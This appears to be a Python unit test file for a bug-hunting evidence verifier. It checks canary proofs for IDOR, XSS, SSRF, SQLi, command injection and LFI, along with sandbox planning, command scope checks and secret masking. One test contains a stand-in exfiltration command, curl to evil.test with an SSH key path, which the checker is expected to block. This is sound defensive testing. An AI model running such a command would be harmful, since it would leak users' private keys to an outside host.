import sys
import unittest
from pathlib import Path
sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
import evidence_verifier as ev


class CanaryTest(unittest.TestCase):
    def test_idor_proven_and_severity_preserved(self):
        plan = ev.canary_plan("idor", "hunt-1")
        r = ev.verify_evidence({
            "class": "idor", "severity": "High",
            "expected_hash": plan["expected_hash"],
            "observed": {
                "owner_account": "a", "attacker_account": "b",
                "private_value_hash": plan["expected_hash"]},
            "negative_control": {"denied": True}})
        assert r["verdict"] == "proven"
        assert r["severity"] == "High"
        assert r["severity_preserved"] is True

    def test_idor_same_account_refuted(self):
        plan = ev.canary_plan("idor", "hunt-1")
        r = ev.verify_evidence({
            "class": "idor",
            "expected_hash": plan["expected_hash"],
            "observed": {
                "owner_account": "a", "attacker_account": "a",
                "private_value_hash": plan["expected_hash"]},
            "negative_control": {"denied": True}})
        assert r["verdict"] == "refuted"

    def test_xss_and_ssrf_canaries(self):
        x = ev.canary_plan("xss", "s")
        r = ev.verify_evidence({
            "class": "xss", "expected_hash": x["expected_hash"],
            "observed": {"executed": True,
                         "token_hash": x["expected_hash"],
                         "evidence_hash": "a" * 64},
            "negative_control": {"executed": False}})
        assert r["verdict"] == "proven"
        s = ev.canary_plan("ssrf", "s")
        r = ev.verify_evidence({
            "class": "ssrf",
            "expected_hash": s["expected_hash"],
            "observed": {"token_hash": s["expected_hash"],
                         "callback_count": 2},
            "negative_control": {"callback_count": 0}})
        assert r["verdict"] == "refuted"  # not one-time

    def test_sqli_differential_and_cmdi_arithmetic(self):
        r = ev.verify_evidence({
            "class": "sqli",
            "observed": {"true_response": True,
                         "false_response": False,
                         "delay_s": 5.0, "threshold_s": 2.0},
            "negative_control": {"delay_s": 0.1}})
        assert r["verdict"] == "proven"
        plan = ev.canary_plan("cmdi", "seed-9")
        a, b = plan["operands"]
        r = ev.verify_evidence({
            "class": "cmdi",
            "expected_hash": plan["expected_hash"],
            "observed": {"result": a * b},
            "negative_control": {"result": None}})
        assert r["verdict"] == "proven"

    def test_lfi_control_and_not_run_and_lead(self):
        r = ev.verify_evidence({
            "class": "lfi",
            "observed": {"root_entry": True, "uid_zero": True},
            "negative_control": {"root_entry": False}})
        assert r["verdict"] == "proven"
        assert ev.verify_evidence(
            {"class": "xss"})["status"] == "NOT RUN"
        assert ev.verify_evidence(
            {"class": "race"})["verdict"] == "lead"
        assert ev.canary_plan("race", "s")["verdict"] == \
            "lead-only"


class SandboxTest(unittest.TestCase):
    SPEC = {"scope_hosts": ["app.example.com",
                            "*.example.com"]}

    def test_plan_valid_bwrap_and_network(self):
        plan = ev.sandbox_plan(self.SPEC)
        assert plan["validation"]["verdict"] == "valid"
        assert "--clearenv" in plan["bubblewrap_argv"]
        assert "/home" in plan["bubblewrap_argv"]
        assert "nftables" in plan["network_plan"]["mechanism"]
        assert "NOT RUN" in plan["status"]

    def test_plan_rejects_open_network_and_secrets(self):
        bad = ev.sandbox_plan({
            "scope_hosts": ["app.example.com"],
            "network": "open", "hide_secrets": False,
            "writable": ["workdir", "home"]})
        assert bad["validation"]["verdict"] == "rejected"
        assert len(bad["validation"]["problems"]) >= 3
        assert ev.sandbox_plan(
            {})["validation"]["verdict"] == "rejected"

    def test_command_check_scope_and_escape(self):
        plan = ev.sandbox_plan(self.SPEC)
        ok = ev.command_check(
            plan, ["curl", "https://app.example.com/api"])
        assert ok["verdict"] == "allowed"
        assert len(ok["log_record"]["hash"]) == 64
        bad = ev.command_check(
            plan, ["curl", "https://evil.test/",
                   "/home/user/.ssh/id"])
        assert bad["verdict"] == "blocked"
        assert len(bad["problems"]) == 2


class LessonTest(unittest.TestCase):
    def test_masking_removes_host_token_email(self):
        r = ev.lesson_record({
            "class": "idor",
            "text": "on https://app.example.com token "
                    "sk-abcdefgh12345678 mail a@b.com "
                    "ip 10.0.0.5 cookie=session123",
            "signals": ["profile", "api"]})
        assert r["verdict"] == "stored"
        text = r["lesson"]["text"]
        for leak in ("example.com", "sk-abcdefgh",
                     "a@b.com", "10.0.0.5", "session123"):
            assert leak not in text

    def test_recall_ranks_and_refuses_unmasked(self):
        good = ev.lesson_record({
            "class": "idor", "text": "profile id swap",
            "signals": ["profile", "api"]})["lesson"]
        dirty = {"class": "xss", "text": "Bearer abcdefgh123",
                 "signals": ["profile"],
                 "fingerprint": "x" * 16}
        r = ev.recall_lessons(
            [good, dirty], "profile api idor surface")
        assert r["verdict"] == "recalled"
        assert r["lessons"][0]["lesson"]["class"] == "idor"
        assert r["refused_unmasked"] == 1
        assert r["denominator"] == 2


if __name__ == "__main__":
    unittest.main()
